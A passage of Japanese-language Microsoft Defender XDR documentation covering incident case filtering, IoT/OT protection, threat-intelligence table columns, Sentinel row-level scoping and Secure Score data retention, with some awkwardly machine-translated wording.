- 優先度スコア
- タグ
- Severity
- 調査の状態
- Category
- 検出ソース
- サービス ソース
- 製品名
- 期限日
- 最終更新者
- アラート ポリシー
- データ ストリーム
- 機密ラベル
- Status
- 割り当て先
- Classification
- 決意
- デバイス グループ
- OSプラットフォーム
- 作成日
- 作成者
- ワークスペース
- クラウドスコープ
- サブスクリプション ID
- AI エージェント
- 関連脅威
- 所有チーム
- Channel

インシデントケースを絞り込む方法:

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **[Cases]** (ケース) を選択します。
3. **インシデント**を選択してください。
4. **[フィルターの追加]** を選択します。
5. 1つ以上のフィルターを選択してください。
6. 適用したいフィルターの値を選択してください。
7. 適用されたフィルターを消すには **「すべてリセット** 」を選択してください。

### フィルターセットの作成

よく使うフィルターセットを使って保存しましょう。 フィルターセットは、分析者が高優先度のケース、チームに割り当てられたケース、または特定のチャネルのケースなど、特定のケースビューに戻るのに役立ちます。

フィルターセットを作成するには:

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **[Cases]** (ケース) を選択します。
3. **インシデント**を選択してください。
4. **「選択済みフィルターセット**」ドロップダウンを選択してください。
5. 「 **フィルターセットを作成」**を選択します。
6. フィルターセットに含めたいフィルターを選択します。
7. フィルターセットを保存するには **「保存** 」を選択し、「 **保存して適用** 」を選択して保存して適用してください。

### 時間範囲を指定する

タイムレンジセレクターを使って、リストにどのインシデントケースが表示されるかを制御してください。

時間範囲を指定するために:

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **[Cases]** (ケース) を選択します。
3. **インシデント**を選択してください。
4. タイムレンジセレクターを選択してください。
5. 利用可能な時間帯から1つを選択してください:

    - **過去24時間**
    - **過去3日間**
    - **過去7日間**
    - **過去30日間**
    - **過去180日間**
    - **カスタム範囲**

### 列をカスタマイズする

カスタマイズ **列** を使って、インシデントケースリストに表示される列を選び、順序を変更してください。

列をカスタマイズするには:

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **[Cases]** (ケース) を選択します。
3. **インシデント**を選択してください。
4. **列をカスタマイズ** を選択します。

    [Image: Microsoft Defender ポータルのインシデントケースの「カスタマイズ列」ペインのスクリーンショット。]
5. 表示または非表示したい列を選択したり、消したりしてください。
6. 列をドラッグして順番を変えます。
7. **を選択して**を適用します。

### インシデント ケースを検索

検索を使って、名前や事件IDで特定の事件を検索してください。

インシデントケースを検索するには:

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **[Cases]** (ケース) を選択します。
3. **インシデント**を選択してください。
4. 検索ボックスに事件のケース名またはケースIDを入力してください。
5. 結果から事故事例を選択します。

### 輸出事故の事例

**Export**を使って、報告、レビュー、オフライン分析のために事件リストデータをエクスポートできます。

事故事例をエクスポートするには:

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **[Cases]** (ケース) を選択します。
3. **インシデント**を選択してください。
4. 必要に応じて一覧をフィルター処理します。
5. **エクスポート**を選択します。

エクスポートされたファイルには、現在のフィルターと列に基づくインシデントケースリストのデータが含まれています。

### インシデント ケースを開く

注意が必要なインシデントケースを特定したら、要約、攻撃ストーリー、アラート、資産、調査、証拠、活動、添付ファイル、タスクを確認するために開いてください。

インシデントケースを開始するには:

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **[Cases]** (ケース) を選択します。
3. **インシデント**を選択してください。
4. 事件のケース名を選択してください。

詳細については、[Microsoft Defenderポータルの「インシデントケースを調査](https://learn.microsoft.com/ja-jp/defender-xdr/investigate-incident-cases)する」をご覧ください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/protect-against-iot-ot-threats"} -->
## IoT/OT セキュリティ - エンタープライズ IoT と OT 資産を保護する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/protect-against-iot-ot-threats
- Summary: Defender for IoT が IoT および OT デバイスを検出して監視し、IoT および OT デバイスによって発生する脅威から環境を保護する方法について説明します。

モノのインターネット (IoT) は、家庭や企業で使用される何十億ものスマート デバイスを接続し、オペレーション テクノロジ (OT) は工場設備や重要なインフラストラクチャなどの産業用システムに焦点を当てています。 OT/IoT 環境のセキュリティ保護には、アンマネージド デバイス、攻撃面の増加、従来のセキュリティ制御の欠如など、固有の課題があります ( セキュリティの課題をさらに確認してください)。

運用の信頼性と安全性を維持するには、組織はこれらの環境で固有のリスクがあるため、 [カスタマイズされた IoT/OT セキュリティ アプローチ](https://learn.microsoft.com/ja-jp/defender-for-iot/microsoft-defender-iot) を使用する必要があります。 IoT のMicrosoft Defenderは、これらの固有のリスクに対処し、OT 環境の可視性や高度な脅威保護など、包括的な OT セキュリティを提供します。

この記事では、IoT/OTのセキュリティ課題や、DefenderがDefender for IoTを活用してエンタープライズIoTおよびOTデバイスを検出・監視する方法について学びます。

注:

Microsoft E5 および E5 Security のお客様は、ライセンスの一部としてエンタープライズ IoT セキュリティを有効にすることができます。 さまざまなライセンスでサポートされている Enterprise IoT デバイス保護 の詳細について説明します。

### エンタープライズ IoT セキュリティの課題

IoT/OT デバイスを従来のセキュリティ監視システムで保護できない場合、新しいイノベーションの各波によって、これらの IoT デバイスと OT ネットワーク全体でリスクと攻撃の可能性が高まります。

具体的には、エンタープライズ IoT セキュリティの課題は次のとおりです。

- 管理されていない IoT デバイスに対する可視性がないため、重大な死角を生み出し、企業の攻撃対象領域を増やします。
- 複雑なデバイス認証と ID 管理。パスワード ベースの認証などの従来のセキュリティ モデルでは不十分なことがよくあります。
- データ暗号化が不十分な大量の機密データ。
- 組み込みのセキュリティ制御とセキュリティのベスト プラクティスがないため、エンタープライズ IoT デバイスが高度な攻撃のターゲットになりやすくなります。
- 計算容量が限られているため、暗号化、認証、ファームウェアの更新などの標準的なセキュリティ対策を実装することが困難になります。

### Defender for EndpointおよびDefenderにおけるエンタープライズIoTデバイス保護

Microsoft Defender for EndpointおよびDefenderにおける[エンタープライズIoTセキュリティ](https://learn.microsoft.com/ja-jp/defender-for-iot/enterprise-iot)は、IoTデバイスに対してリスクや曝露レベル、脆弱性、推奨事項などのIoT特有のセキュリティ価値を提供します。

ネットワーク上のエンドポイントを監視している間、既存の Defender for Endpoint エージェントは、監視対象のエンドポイント上のエンタープライズ IoT 資産を検出、識別、評価、およびセキュリティで保護します。

次の表では、さまざまなライセンスでサポートされている保護について説明します。

| ライセンス | デバイス検出 | 脅威の検出 - マネージド/アンマネージド デバイス | VM | セキュリティに関する推奨事項 | 有効にする方法 |
| --- | --- | --- | --- | --- | --- |
| Microsoft Defender for Endpoint P2（エンドポイント保護ソフトウェア） | ✅ | ✅ | ❌ | ❌ | - [無料試用版から始める](https://learn.microsoft.com/ja-jp/defender-for-iot/enterprise-iot-get-started#set-up-a-standalone-trial-license) - [スタンドアロンのフル ライセンス](https://learn.microsoft.com/ja-jp/defender-for-iot/enterprise-iot-get-started#set-up-a-standalone-full-license)を購入します。 |
| Enterprise IoT アドオン デバイス ライセンス (MDE P2 へのアドオン) | ✅ | ✅ | ✅ | ✅ | [エンタープライズ IoT セキュリティを有効にする](https://learn.microsoft.com/ja-jp/defender-for-iot/enterprise-iot-get-started#add-enterprise-iot-security-in-the-defender-portal) |
| E5^1^ | ✅ | ✅ | ✅ | ✅ | [エンタープライズ IoT セキュリティを有効にする](https://learn.microsoft.com/ja-jp/defender-for-iot/enterprise-iot-get-started#add-enterprise-iot-security-in-the-defender-portal) |

^1^MDE P2 ライセンスとエンタープライズ IoT アドオンが含まれます。 各 E5 ユーザー ライセンスは、5 つのエンタープライズ IoT アドオン デバイス ライセンスをサポートします。

#### サポート対象のデバイス

エンタープライズ IoT 保護には、IT ネットワークに接続されているデバイス (VoIP (VoIP)、プリンター、スマートテレビなど) が含まれます。

#### 主な機能

| 機能 | 場所 | 詳細情報 |
| --- | --- | --- |
| 完全なエンタープライズ IoT インベントリのエンタープライズ IoT 資産を検出する | **資産 &gt; デバイス &gt; IoT デバイス** | [デバイス インベントリの概要](https://learn.microsoft.com/ja-jp/defender-endpoint/machines-view-overview) |
| エンタープライズ IoT 資産によってトリガーされるアラートを確認する | **[デバイスの詳細**] ページ &gt; [**Alerts**] タブ | - [Defender for Endpoint アラート](https://learn.microsoft.com/ja-jp/defender-endpoint/review-alerts)の詳細を確認します。- Microsoft 365 Defender [Evaluation & Tutorials ページ](https://security.microsoft.com/tutorials/all)で利用できる Raspberry Pi シナリオを使用して、Microsoft 365 Defender for Enterprise IoT のアラートをシミュレーションします。 |
| エンタープライズ IoT 資産のセキュリティに関する推奨事項を確認する | **[デバイスの詳細**] ページ &gt; [**セキュリティに関する推奨事項**] タブ | [Defender for Endpoint のセキュリティに関する推奨事項](https://learn.microsoft.com/ja-jp/defender-endpoint/device-discovery#vulnerability-assessment-on-discovered-devices) |
| エンタープライズ IoT 資産に関連する脆弱性を検出する | **[デバイスの詳細**] ページ &gt; [**検出された脆弱性**] タブ | [組織内の脆弱性](https://learn.microsoft.com/ja-jp/defender-vulnerability-management/tvm-weaknesses) |
| 高度なハンティング クエリを使用して [カスタム アラート ルールを作成](https://learn.microsoft.com/ja-jp/defender-for-iot/enterprise-iot-manage#advanced-hunting-queries-for-enterprise-iot) したり、すべてのデバイスで [脆弱性を収集](https://learn.microsoft.com/ja-jp/defender-for-iot/enterprise-iot-manage#advanced-hunting-queries-for-enterprise-iot) したりします | Defender ポータルの**高度なハンティング** ページ |  |

### OT デバイスへの保護の拡張

Defender for Endpoint エージェントがエンタープライズ IoT 資産に対して提供する保護を超えるために、Defender for IoT は関連する内部ネットワークの OT 資産に対する完全な可視性とセキュリティ保護を提供します。

詳細情報:

- OT 保護を有効にするために [Defender for IoT をオンボード](https://learn.microsoft.com/ja-jp/defender-for-iot/get-started)します。
- Defender for IoT が対応する[OT 固有のセキュリティ ユース ケース](https://learn.microsoft.com/ja-jp/defender-for-iot/microsoft-defender-iot#what-are-the-main-defender-for-iot-use-cases)について説明します。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/query-threat-intelligence"} -->
## Microsoft Defenderで脅威インテリジェンスを検索 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/query-threat-intelligence
- Summary: ThreatIntelEntitiesテーブルを使って、高度なハンティングでMicrosoftの組み込み脅威インテリジェンスをクエリする方法を学びましょう。

高度なハンティングで`ThreatIntelEntities`テーブルを使い、既知の侵害指標(IOC)、脅威アクター、悪意あるインフラを含むMicrosoftの組み込み脅威インテリジェンスをクエリします。 このインテリジェンスを環境内の活動と相関させ、脅威ハンティング、カスタム検出、対応を支援します。

### 高度なハンティングにおける脅威インテリジェンスをクエリする

`ThreatIntelEntities`テーブルには組み込みの脅威インテリジェンスが用意されています。

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **「高度な狩猟」**を選択してください。
3. **スキーマ**を選択します。
4. **脅威インテリジェンス**グループを拡大しろ。
5. `ThreatIntelEntities` テーブルを選択します。

### ThreatIntelEntitiesのテーブルカラム

`ThreatIntelEntities`表には以下の列が含まれています:

| Column | タイプ | Description |
| --- | --- | --- |
| `TenantId` | 文字列 | Log Analytics ワークスペースの ID。 |
| `Id` | 文字列 | インジケーター STIX オブジェクトを一意に識別する値。 |
| `SourceSystem` | 文字列 | エンティティを収集したソースシステム。 |
| `LastUpdateMethod` | 文字列 | エンティティを最後に更新したコンポーネントです。 |
| `AdditionalFields` | dynamic | エンティティに関連付けられたタイプ固有のフィールド。 |
| `Data` | dynamic | すべてのオブジェクトプロパティは [STIX 2.1仕様](https://docs.oasis-open.org/cti/stix/v2.1/os/stix-v2.1-os.html)に従ってフォーマットされています。 |
| `IsActive` | bool | インジケーターがアクティブで検出に有効かどうかを示します。 |
| `Revoked` | bool | 指標が取り消されたかどうかを示します。 |
| `ValidUntil` | datetime | 指標が表す行動に対して無効とみなされる時点でのことです。 |
| `ValidFrom` | datetime | 指標がその行動に対して有効とみなされる時間点。 |
| `Created` | datetime | インジケーターが作成された日時。 |
| `Modified` | datetime | インジケーターが最後に修正された日時。 |
| `Tags` | 文字列 | インジケーターに関連するタグ。 |
| `Confidence` | int | データの正確性に対する創造者の自信。 値は0から100まででなければなりません。 |
| `Pattern` | 文字列 | インジケーターの検出パターンは、STIXパターンとして表現されることもあります。 |
| `ObservableKey` | 文字列 | パターン内の等式比較の左辺全体。 |
| `ObservableValue` | 文字列 | パターン内の等価比較の右辺全体です。 |
| `Type` | 文字列 | テーブルの名前です。 |

### 脅威インテリジェンスの対象範囲を拡大

Microsoft Sentinelを使って、外部の脅威インテリジェンスフィードをMicrosoft Defenderのデータと統合しましょう。

詳細については、「[Microsoft Sentinelの脅威インテリジェンス](https://learn.microsoft.com/ja-jp/azure/sentinel/understand-threat-intelligence)」を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/scoping"} -->
## Microsoft Sentinel のスコープを構成する (行レベル RBAC) - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/scoping
- Summary: Microsoft Sentinelスコープを作成して適用し、行レベルでデータへのアクセスを制御します。

Microsoft Sentinelスコーピングでは、行レベルのロールベースのアクセス制御 (RBAC) が提供され、ワークスペースの分離を必要とせずに詳細な行レベルのアクセスが可能になります。 Microsoft Sentinelスコープを使用すると、複数のチームが共有Microsoft Sentinel環境内で安全に運用でき、テーブルとエクスペリエンス全体で一貫性のある再利用可能なスコープ定義を使用できます。

Microsoft Defender ポータルでスコープを構成します。 Azure ポータル (イビサ) の Sentinel では、スコープはサポートされていません。 始める前に、スコーピングの設定に必要な 条件 を満たしているか確認してください。

### Microsoft Sentinelスコーピングとは

Microsoft Sentinelスコープを設定すると、Defender ポータルでアクセス許可の管理が拡張され、管理者はSentinel テーブル内のデータの特定のサブセットにアクセス許可を付与できます。 スコープを作成するには、次の手順を実行します。

- 論理的スコープを定義する: 組織構造 (事業部門別、リージョン別、またはデータ秘密度別) に沿った範囲の定義を作成する
- ユーザーまたはグループを範囲に割り当てる: 統合 RBAC (ロールベースのアクセス制御) を使用して、特定のユーザーまたはグループを 1 つ以上の範囲に割り当てる
- 取り込み時にデータ行にタグ付けする: Table Management を使用してテーブル内の行にスコープ タグを適用することで、新しく取り込まれるデータに自動的にタグ付けするルールを作成できます
- スコープによるアクセス制限:割り当てられたスコープに基づいてアラート、インシデント、ハンティングクエリ、データレイク探索へのユーザーアクセスを制限します

注:

スコープは加算されます。 複数のロールを割り当てられたユーザーは、すべての割り当てから最も幅広いアクセス許可を取得します。 例えば、Entraのグローバルリーダーロールと*Systemテーブル*にスコープ権限を提供するDefender URBACの役割の両方を持っている場合、Entraロールのおかげでシステムテーブルのスコープに制限されません。 別の例として、Microsoft Defenderでワークスペースに対して同じ役割権限を持ち、2つの異なるスコープを持つ場合、両方のスコープに対してその権限を持っています。

スコープは、取り込み時変換をサポートする Sentinel テーブルに適用されます。

### Microsoft Sentinel スコープのユース ケース

Microsoft Sentinelスコープは、次のシナリオで役立ちます。

- **分散型またはフェデレーション型SOCチーム**:大企業やMSSPでは、異なるチームが特定の地域、事業部門、または顧客を担当するフェデレーション型SOCモデルが運用されていることが多いです。 スコープを使用すると、各 SOC チームは共有 Sentinel ワークスペース内で独立して動作し、関連のないデータにアクセスすることなく、ドメイン内の脅威を調査して対応できます。
- **外部の非セキュリティチーム向けのスコープアクセス**:ネットワーク、ITオペレーション、コンプライアンスなどのチームは、広範なセキュリティコンテンツの可視化を必要とせずに特定の生データソースへのアクセスを必要とすることが多いです。 行レベルのスコープを使用すると、これらの外部チームは、関数に関連するデータにのみ安全にアクセスできます。
- **機密データ保護**:最小権限のデータアクセス方式を適用し、機密情報が認可されたユーザーのみアクセスできるようにすることで、特定のデータやテーブルを保護します。

### 前提条件

開始する前に、次の前提条件を確認してください。

- **Microsoft Defender ポータルへのアクセス**:`https://security.microsoft.com`
- **Defender ポータルにオンボードされた Microsoft Sentinel ワークスペース**: ロールとアクセス許可を割り当てる前に、Sentinel ワークスペースを Defender ポータルで利用できるようにしておく必要があります。
- **統合 RBAC で Sentinel を有効にする**: この機能を使用する前に、[URBAC で Microsoft Sentinel を有効にする](https://learn.microsoft.com/ja-jp/defender-xdr/manage-rbac)必要があります。
- **必要なアクセス許可**: 範囲を割り当て、テーブルにタグ付けする担当者向け。
    - スコープと割り当てを作成するための**セキュリティ認可(管理)**権限(URBAC)
    - テーブル管理用の **Data Operations (Manage)** および **Alerts (Manage)** 権限 (URBAC)
    - **サブスクリプション所有者**、またはデータ コレクション ルール (DCR) を作成する `Microsoft.Insights/DataCollectionRules/Write` アクセス許可が割り当てられている

### 手順 1: Sentinel スコープを作成する

Sentinel スコープを作成するには、次の手順に従います。

1. Microsoft Defender ポータルで、[**System**&gt;**Permissions**] に移動します。
2. [**Microsoft Defender XDR**] を選択します。
3. **[スコープ]** タブを開きます。
4. **Sentinel スコープの追加** を選択します。
5. スコープ名と省略可能な説明を入力します。
6. [ **スコープの作成] を選択します**。

複数のスコープを作成し、各スコープのカスタム スコープ名と説明を定義して、組織の構造とポリシーを反映させることができます。

注:

テナントごとに最大 100 個の一意のSentinelスコープを作成できます。

[Image: 「Sentinelスコープの追加」タブとダイアログのスクリーンショット。]

### 手順 2: ユーザーまたはグループにスコープ タグを割り当てる

ユーザーまたはグループにスコープ タグを割り当てるには、次の手順に従います。

1. [ **アクセス許可]** で、[ **ロール** ] タブを開きます。
2. [ **カスタム ロールの作成**] を選択します。
3. ロールの名前と説明を入力し、[ **次へ**] を選択します。

    [Image: カスタムロールの名前と説明を作成するためのダイアログのスクリーンショット。]
4. ロールに必要なアクセス許可を割り当て、[適用] を選択 **します**。

    [Image: カスタムロールに権限を割り当てるためのダイアログのスクリーンショット。]
5. **割り当て**で名前を入力し、次を選択します:

    - ユーザーまたはユーザー グループ (Microsoft Entra ID グループ)
    - データ ソースとデータ コレクション (Sentinel ワークスペース)
6. **Scope** で、**編集** を選択します。
7. このロールに割り当てるスコープを 1 つ以上選択します。
8. ロールを保存します。

複数のワークスペースに対して複数のスコープにユーザーを同時に割り当て、割り当てられたすべてのスコープからアクセス権の集計を行うことができます。 制限付きユーザーは、割り当てられたスコープに関連付けられている SIEM データにのみアクセスできます。

注:

Sentinel スコープは、Defender XDR RBAC ロールにのみ割り当てることができます。 ワークスペースのAzure RBAC アクセス許可と Entra グローバル ロールのアクセス許可はサポートされていません。 Jupyter Notebooks など、行レベルの RBAC を使用できないエクスペリエンスでは、スコープ付きユーザーがそれらのワークスペースのデータを表示することはできません。

[Image: Sentinel スコープをカスタムロールに割り当てるスクリーンショット。]

### 手順 3: スコープを使用してテーブルにタグを付けます

インジェスト中にデータにタグを付けることでスコープを適用します。 このタグ付けプロセスでは、新しく取り込まれたデータにスコープ タグを適用するデータ収集規則 (DCR) が作成されます。

テーブルにタグを付ける前に、次の制限に注意してください。

- インジェスト時変換をサポートするテーブルにのみタグを付けることができます。 CLv1 上に構築されたカスタム テーブルはサポートされていません。CLv2 テーブルがサポートされています。
- XDR テーブルはサポートされていません。これには、XDR テーブルをデータレイクに長期保存することも含まれます。
- 変換はターゲットワークスペースを含む同じAzureサブスクリプション内でのみ追加できます。
- 新しく取り込まれたデータにのみタグを付けることができます。 以前に取り込まれたデータは含まれず、さかのぼってスコープを設定することはできません。
- Log Analytics テーブル`SecurityAlerts`および`SecurityIncidents`は、それらを生成した生テーブルからスコープを自動的に継承しないため、スコープ付きユーザーは既定でアクセスできません。 回避策として、次のいずれかを実行してください。
    - スコープが自動的に継承される XDR `AlertsInfo` テーブルと `AlertsEvidence` テーブルを使用します。
    - これらのLog Analytics テーブルにスコープを手動で適用します。 このメソッドはテーブル内の属性に限定され、ソース データ テーブルからの継承と同等ではない可能性があります。

テーブルにタグ付けするには、次の方法を使用します。

1. Microsoft Sentinelで、[**構成**&gt;**テーブル]** に移動します。
2. インジェスト時間変換をサポートするテーブルを選択します。
3. [ **スコープ タグ ルール] を選択します**。

    [Image: スコープタグルールタブのスクリーンショット。]
4. [ **RBAC のスコープ タグの使用を許可する** ] トグルを有効にします。
5. **Scope tag rule** の切り替えを有効にします。
6. [transformKQL でサポートされている演算子と制限](https://learn.microsoft.com/ja-jp/azure/azure-monitor/essentials/data-collection-transformations)を使用して行を選択する KQL 式を定義します。

    場所によってスコープを設定する例:

    ```kql
    Location == 'Spain'
    ```
7. 式に一致する行に適用するスコープを選択します。
8. ルールを保存します。

新しく取り込まれたデータにのみタグを付けることができます。 以前に取り込まれたデータは含まれません。 スコープタグのルールを保存した後、そのルールが適用されるまでに最大1時間かかることがあります。

ヒント

同じテーブルに複数のスコープ タグ ルールを作成して、異なるスコープを持つ異なる行にタグを付けることができます。 レコードは複数のスコープに同時に属できます。

[Image: テーブルスコープタグルールのスクリーンショット。]

#### DCRを使って手動でデータをタグ付けします

もし組織がMicrosoft Defenderポータルの外でテーブルスキーマや取り込み時間変換を管理しているなら、Azure Monitorに直接スコープタグを適用できます。 このオプションは、CI/CDを含む直接構成および自動展開ワークフローの両方をサポートします。 Microsoft Sentinelでテーブルのスコープアクセスを有効にする前に、テーブルスキーマとDCRの設定を完了してください。

1. テーブル スキーマに、`string` データ型を持つ `SentinelScope_CF` という名前のカスタム列を追加します。 詳細については、「[Log Analytics ワークスペースのテーブルを管理する](https://learn.microsoft.com/ja-jp/azure/azure-monitor/logs/manage-logs-tables#view-table-properties)」を参照してください。
2. テーブルのDCRを作成または更新してください。 各行で Microsoft Sentinel の範囲のスコープ値を `SentinelScope_CF` に入力する変換を追加します。 DCRの選択および設定に関するガイダンスについては、「[データ変換を設定する](https://learn.microsoft.com/ja-jp/azure/sentinel/configure-data-transformation)」をご覧ください。
3. Microsoft Defender ポータルで、**Microsoft Sentinel**&gt;**Configuration**&gt;**Tables** に移動します。
4. テーブルを選択し、次に **スコープタグルール**を選択します。
5. **スコープ タグによるアクセス制御**を**オン**に設定してください。 **[ルール状態]** を **[オフ]** のままにします。DCR がタグを適用するためです。

    [Image: スコープタグ付けペインのスクリーンショットで、スコープタグがオン、ルールステータスがオフに設定された状態で「コントロールアクセス」が表示されています。]
6. **保存**を選びます。

注:

**[範囲タグ付きのコントロール アクセス]** を有効にすると、DCR によってタグ付けされた行に対して範囲が設定されているアクセスが有効になります。 `SentinelScope_CF`列を作成したり、DCRを更新したりしません。

### 手順 4: スコープ付きデータにアクセスする

スコープを作成、割り当て、テーブルに適用すると、スコープ付きユーザーは、割り当てられたスコープに基づいてMicrosoft Sentinelエクスペリエンスにアクセスできます。 新しく取り込まれたデータはすべて、スコープで自動的にタグ付けされます。 履歴 (以前に取り込まれた) データは含まれません。 スコープ付きユーザーは、明示的にスコープが設定されていないデータを表示できません。 スコープ外のユーザーは、ワークスペース内のすべてのデータを表示できます。

スコープ付きユーザーは、次のことができます。

- スコープ付きデータから生成されたアラートを表示します。
- アラートにリンクされているすべてのイベントにアクセスできる場合は、アラートを管理します。
- 少なくとも 1 つのスコープ付きアラートを含むインシデントを表示します。
- インシデントが基になるすべてのアラートにアクセスでき、必要なアクセス許可を持っている場合は、インシデントを管理します。
- スコープ指定された行に対してのみ高度なハンティング クエリを実行します。
- Sentinel レイク内のデータ（スコープを持つテーブル）をクエリして探索する。
- Sentinel スコープに基づいてアラートとインシデントをフィルター処理します。

アラートは、基になるデータからスコープを継承します。 少なくとも 1 つのアラートがスコープ内にある場合は、インシデントが表示されます。

クエリと検出ルールで分析のスコープを参照するには、`SentinelScope_CF` カスタム フィールドを使用します。

注:

カスタム検出や分析ルールを作成する際は、KQLのこれらのルールの `SentinelScope_CF` 列を投影し、アラートが正しくスコープを継承するようにする必要があります。 この列を投影しない場合は、スコープ付きルールであっても、スコープ付きユーザーには表示されないスコープなしアラートが生成されます。

[Image: Sentinel スコープでフィルタリングされたアラートのスクリーンショット。]

### Microsoft Sentinel の適用範囲の制限事項

[Image: カスタム検出ルールの特定のスコープを選択するスクリーンショット。]

1. 対象範囲外のユーザーの場合は、[ **すべてのデータ**] を選択することもできます。 「**すべてのデータ**」を選択すると、ルールはスコープなしとなり、すべてのデータに適用され、スコープなしのユーザーのみが閲覧・編集可能です。
2. ウィザードを完了し、ルールを保存します。

    [Image: スコープ付きのカスタム検出ルールのレビューステップのスクリーンショット。]

スコープ付きカスタム検出では、次の制限に注意してください。

- `AlertInfo` と `AlertEvidence` 上のカスタム検出ではスコープが無視され、すべてのデータを処理します。
- スコープなしテーブルにスコープ検出を作成しないでください。 これらの検出は常に結果を返しません。
- スコープ付きの検出では、XDR テーブルでカスタム頻度を使えません。 XDRテーブルはSentinelでスコープが解除されているため、スコープなしの検出のみがクエリ可能です。

#### スコープ付き自動化規則を作成する

スコープ付き自動化規則を作成するには、次の手順に従います。

1. 注:

    [Microsoft Defender ポータル](https://security.microsoft.com/)で自動化ページを開くには、パッケージのパスを使用してください:

    - DefenderポータルのMicrosoft Sentinelでは、**Microsoft Sentinel**&gt;**Configuration**&gt;**Automation**。
    - ISOCのメインナビゲーションメニューで: **オートメーション**。
2. **[拡張ルール**] タブを開きます。

    [Image: 自動化の強化ルールタブのスクリーンショット。]
3. [ **作成]** を選択して新しいオートメーション ルールを追加し、オートメーション ルールの詳細を入力します。

    [Image: 新しい強化オートメーションルールの作成スクリーンショット。]
4. ルールに適用する **Sentinel スコープ** を選択します。

    - スコープ付きユーザー (1 つ以上の Sentinel スコープが割り当てられている) の場合は、スコープを選択する必要があります。
    - 対象範囲外のユーザーの場合は、[ **使用可能なすべてのスコープと今後の Sentinel スコープ**] を選択できます。

    [Image: オートメーション ルールの Sentinel のスコープ セレクターを示すスクリーンショット。]
5. ルールを保存します。

自動化ルールは、ルール用に選択した Sentinel スコープに関連付けられたデータに適用され、そのスコープに割り当てられたユーザーにのみ表示されます。

注:

プレイブックとインテグレーションでは、Sentinel のスコープ指定はまだサポートされていません。

### スコープ付きデータでのアクセス許可とアクセスのしくみ

次の点では、Microsoft Sentinelでのアクセス許可とスコープ付きアクセスの動作について説明します。

- インシデント内の少なくとも 1 つのアラートにアクセスできる場合、ユーザーはインシデントを表示できます。 インシデントを管理できるのは、インシデント内のすべてのアラートにアクセスし、必要なアクセス許可を持っている場合のみです。
- スコープ付きユーザーは、スコープに関連付けられているデータのみを表示できます。 ユーザーがアクセスできないエンティティがアラートに含まれている場合、ユーザーはこれらのエンティティを表示できません。 ユーザーが関連付けられているエンティティの少なくとも 1 つにアクセスできる場合は、アラート自体を表示できます。
- テーブル全体のスコープを設定するには、すべての行に一致するルールを使用します (たとえば、常に true の条件を使用)。 すでに取り込まれているデータには、後からスコープを適用することはできません。
- スコープ付きユーザーは、別のロールの割り当てでアクセス許可が割り当てられない限り、リソース (検出ルール、プレイブック、オートメーション ルールなど) を管理できません。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/secure-score-data-storage-privacy"} -->
## Microsoft Secure Score のデータ ストレージとプライバシー - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/secure-score-data-storage-privacy
- Summary: Microsoft Secure スコアが、収集するプライバシーとデータを処理する方法について説明します。

このセクションでは、セキュリティ スコアのプライバシーとデータ処理に関してよく寄せられる質問について説明します。

### データの保存場所

セキュリティ スコアは、欧州連合、英国、または米国の Microsoft Azure データセンターで動作します。 サービスによって収集された顧客データは、(a) プロビジョニング中に識別されたテナントの地理的な場所、または (b) Secure Score が別の Microsoft オンライン サービスを使用してそのようなデータを処理する場合は、その他のオンライン サービスのデータ ストレージ ルールによって定義された位置情報に格納されます。

仮名化された形式の顧客データは、米国の中央ストレージおよび処理システムに格納される場合もあります。

構成後、データが格納されている場所を変更することはできません。 これにより、データが存在する地理的な場所を積極的に選択することで、コンプライアンス リスクを最小限に抑える便利な方法が提供されます。

### Microsoft はデータをどのくらいの期間保存しますか? Microsoft のデータ保持ポリシーとは

#### サービス導入時

既定では、アクティブなライセンスに基づいてデータは 90 日間保持されます。

#### 契約終了時または期限切れ時

データは保持され、ライセンスが猶予期間または中断モードの間に使用できます。 この期間の終了時に、期限切れまたは終了したライセンスに関連付けられているデータは、Microsoft のシステムから消去され、関連する契約の終了または有効期限から 90 日以内に回復不能になります。

ヒント

さらに詳しく知りたいですか？ Tech Community 内の Microsoft Security コミュニティにご参加ください: 「[Microsoft Defender XDR Tech Community](https://techcommunity.microsoft.com/t5/microsoft-365-defender/bd-p/MicrosoftThreatProtection)」。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-alert-triage-agent"} -->
## Microsoft Defender の Microsoft Security Copilot セキュリティ アラート トリアージ エージェント (プレビュー) - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-alert-triage-agent
- Summary: セキュリティ チームが AI 主導の推論、優先順位付け、エンリッチメントを使用して大規模にアラートをトリアージするのに役立つ、Microsoft Defender エコシステムの自律エージェントであるセキュリティ アラート トリアージ エージェントについて説明します。

注:

セキュリティアラートトリアージエージェントは [、フィッシングトリアージエージェント](https://learn.microsoft.com/ja-jp/defender-xdr/phishing-triage-agent)と同じエージェントであり、制御された評価におけるトリアージの精度と効率の測定可能な改善を実証しています。 エージェントは、ID アラートとクラウド アラートのサブセットから始まり、Microsoft Defenderのアラートのより広範なセットをトリアージするように拡張されます。 これらの拡張された機能は現在プレビュー段階です。 サポートされているアラートのセットは、時間の経過と同時に増加することが予想されます。

